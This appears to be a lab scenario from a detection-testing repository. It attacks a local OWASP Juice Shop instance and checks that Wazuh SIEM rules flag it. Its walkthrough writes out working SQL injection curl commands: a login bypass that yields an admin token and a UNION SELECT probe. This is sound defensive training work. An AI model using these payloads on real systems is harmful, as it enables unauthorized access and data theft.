# Scenario 05: OWASP Juice Shop Login Bypass & API Abuse

**MITRE ATT&CK technique:** T1190 - Exploit Public-Facing Application
**Target:** OWASP Juice Shop (`bkimminich/juice-shop`) behind Nginx on port 80
**Difficulty:** beginner

## Setup

```bash
cd scenarios/05-juiceshop-web
vagrant up
ANSIBLE_HOST_KEY_CHECKING=False ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Wire Nginx access logs into `/var/ossec/etc/ossec.conf` on `juiceshop-host`:

```bash
vagrant ssh juiceshop-host -c "
sudo sed -i 's|</ossec_config>|  <localfile>\n    <log_format>apache</log_format>\n    <location>/var/log/nginx/access.log</location>\n  </localfile>\n</ossec_config>|' /var/ossec/etc/ossec.conf
sudo systemctl restart wazuh-agent
"
```

## Attack walkthrough (from Kali)

1. **Verify Juice Shop is up:**
   ```bash
   curl -s -o /dev/null -w "%{http_code}\n" http://192.168.56.24/
   ```
   **Expected output:** `200`

2. **Bypass admin login via SQL injection** on `/rest/user/login`:
   ```bash
   curl -s -X POST http://192.168.56.24/rest/user/login \
     -H "Content-Type: application/json" \
     -d '{"email":"'\'' OR 1=1--","password":"x"}'
   ```
   **Expected output:** JSON containing `"authentication":{"token":"eyJ...","bid":1,"umail":"admin@juice-sh.op"}`

3. **Probe sensitive/exposed endpoints** (triggers web scan/404 rules):
   ```bash
   curl -s "http://192.168.56.24/rest/products/search?q=apple%27))%20UNION%20SELECT%201,2,3,4,5,6,7,8,9--" | head -c 300
   ```
   **Expected output:** SQLite error or injected product records in JSON.

## What Wazuh should show

- Nginx logs the `UNION SELECT` query string to `/var/log/nginx/access.log`.
- Built-in rule **31103** (`SQL injection attempt.`, level 7) and custom rule **100300** (level 12 when returning HTTP 200, if [wazuh-rules/sqli-high-severity.xml](../../wazuh-rules/sqli-high-severity.xml) is installed) fire for `agent.name: juiceshop-target`.

## Cleanup

```bash
vagrant destroy -f
```
